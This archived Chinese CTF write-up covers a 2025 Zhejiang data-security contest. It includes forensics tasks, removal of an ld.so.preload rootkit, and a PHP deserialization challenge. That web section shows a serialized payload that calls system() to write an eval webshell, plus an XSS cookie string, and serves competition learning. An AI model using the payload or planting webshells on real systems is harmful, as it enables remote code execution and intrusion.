---
title: 2025浙江省信息通信协会数据安全大赛决赛WriteUp
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/925ae0
published_at: '2025-08-17'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 勒索病毒
- 反序列化
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:5159264e85334e8fe70bab7dbf390c45275127a2e6a9e46be87b039a0e485db4
---

> **原文标题**：2025浙江省信息通信协会数据安全大赛决赛WriteUp
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/925ae0>
> **发布日期**：2025-08-17 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Aug 17, 2025

10 min

中文

[勒索病毒](/tags/%E5%8B%92%E7%B4%A2%E7%97%85%E6%AF%92/) /

[反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

初赛忘了保存，翻了下文件，决赛的附件题就记得几道，其他的都是在线的，没写wp

决赛做出来个人赛几题（secret、大浪淘金方显英雄本色，其他的就忘记了），个人赛能进前7吧。团队赛两个场景题，各有10个flag，工控环境和测试环境。分别外网打内网打到里面好几层，做代理链之类，很可惜，没做出来后面的。第二个场景要制作字典爆破密码，由于进入后台也没成功写文件，这里就不写了，我做的都是简单的，其他wp是来自QK的

相关附件在：https://github.com/TajangSec/2025_ZJ_TGJ_competition

## 个人赛

### 勒索病毒

检查mysql binlog文件，在binlog.000003中有flag

命令：`cat /var/lib/mysql/binlog.000003`

### secret

V20xNGFGb3pkR3RaV0ZKb1dETk9iRmt6Vm5saFdGSTFXREpzZWxneldteGpibXhtWVZjMU1GcFlTbXhqTTFKd1ltMWtPUT09

三次base64

### 大浪淘金方显英雄本色

每种类型文件都被植入了恶意代码或错误代码，请找出，拼接文件名，md5编码后为flag

要求：Hint2：拼接顺序遵循txt>png>pdf的原则，同种⽂件遵循⾸字⺟⼤写>⾸字⺟⼩写>⾸字⺟数字，a-z/0-9的顺序
Hint3：示例：xxxx.txt,xxxx.png,xxxx.pdf

做完两边还在问我><

我电脑有河马查杀，所以扫了一下直接出来5个含有一句话的png

txt是一个个看的

pdf是很多人搞不出来的地方，这里并不是pdf内容有恶意代码

我用的`exiftool .`，然后搜索id时，发现了invalid，总共有五个文件有这个提示

所以这五个就出来了，没想到这题很多人没做出来。

贴一下QK的这题解法

> txt: 用cat * ,然后人肉找
>
> 异常字符有：
>
> `<script>alert(document.cookie)</script>`
>
> 紫薇小区42号
>
> 625311200504206457
>
> 15522489864
>
> 李丽华
>
> png：用strings可以找到一句话木马
>
> pdf: 用acrobat预览，会发现有5个文件没有预览图

预览图，离谱

### 运维题（QK太强了）

这题真不会

查看`/etc/passwd`，发现恶意用户`badguy`，但是删不掉

![](./images/01.webp)

根据给的提示查看`/etc/ld.so.preload`

![](./images/02.webp)

发现`libhash.so`，cat一下发现关键字`sysproc`

![](./images/03.webp)

将`/etc/ld.so.preload`、`libhash.so`删除，再`ps -ef`查看进程，可以发现sysproc（未删除前面两个文件时该进程不可见）

![](./images/04.webp)

将`sysproc kill`掉，找到文件所在位置，删除文件

![](./images/05.webp)

随后删除badguy

![](./images/06.webp)

再次查看check文件时已经有flag了（这里我还盲删了`/root/.ssh`，但猜测应该和本题关系不大）

![](./images/07.webp)

## 团队赛

### WEB1

访问www.zip下载源代码，审计代码

```php
<?php
header("content-type:text/html;charset=utf-8");
include("lib/manager.php");

// 配置项
define('AUTH_USER', 'admin');
define('AUTH_PASS', 'admin@123');
define('SESSION_COOKIE', 'portal_session');

$userInput = isset($_POST['user']) ? $_POST['user'] : die('Access denied: username required');
$passInput = isset($_POST['pass']) ? $_POST['pass'] : die('Access denied: password required');

if($userInput === AUTH_USER && $passInput === AUTH_PASS) {
    echo '<script>alert("Authentication successful!")</script>';
    echo "<h2>Industrial Control Portal</h2>";
    echo "<p>Authenticated as: " . htmlspecialchars($userInput) . "</p>";

    if(!isset($_COOKIE[SESSION_COOKIE])) {
        $sessionObj = new PortalUser(AUTH_USER);
        $encodedData = base64_encode(serialize($sessionObj));
        setcookie(SESSION_COOKIE, $encodedData, time()+3600, "/", "", false, true);
        echo "<p>Session initialized</p>";
    } else {
        $serializedData = base64_decode($_COOKIE[SESSION_COOKIE]);
        unserialize($serializedData);
    }

    echo '<div class="dashboard">
            <h3>Device Monitoring</h3>
            <p>Connected devices: 15</p>
            <p>Firmware version: v3.1.2</p>
          </div>';
} else {
    echo "<script>alert('Invalid credentials!');window.location.href='./index.html';</script>";
}
?>
```

这部分代码表示当用户名密码正确时，会将cookie中的portal_session字段进行反序列化

接下来寻找可执行命令的类，由于auth.php在头部加载了manager.php，重点检查manager.php，找到执行代码类

```php
<?php
include("logger.php");

class AccessGreeter {
    public $greetingCallback;

    public function handleAccess($visitor) {
        if(isset($this->greetingCallback)) {
            call_user_func($this->greetingCallback, $visitor);
        } else {
            echo "Access granted for " . htmlspecialchars($visitor);
        }
    }
}

class PortalUser {
    private $userIdentifier;
    private $accessHandler;

    public function __construct($identifier, $handler = null) {
        $this->userIdentifier = $identifier;
        $this->accessHandler = $handler ? $handler : new AccessGreeter();
    }

    public function __destruct() {
        $this->accessHandler->handleAccess($this->userIdentifier);
    }
}

class EquipmentInterface {
    public $deviceCode;
    public $operation;

    public function __wakeup() {
        if(isset($this->operation)) {
            call_user_func($this->operation, $this->deviceCode);
        }
    }
}
?>
```

最后构造反序列化

![](./images/08.webp)

```bash
O:18:"EquipmentInterface":2:{s:10:"deviceCode";s:41:"echo "<?php eval($_POST[1]);?>" > 111.php";s:9:"operation";s:6:"system";}
```

写入cookie执行，完成种马

![](./images/09.webp)

蚁剑连接，在c:\users\administrator\desktop下找到flag
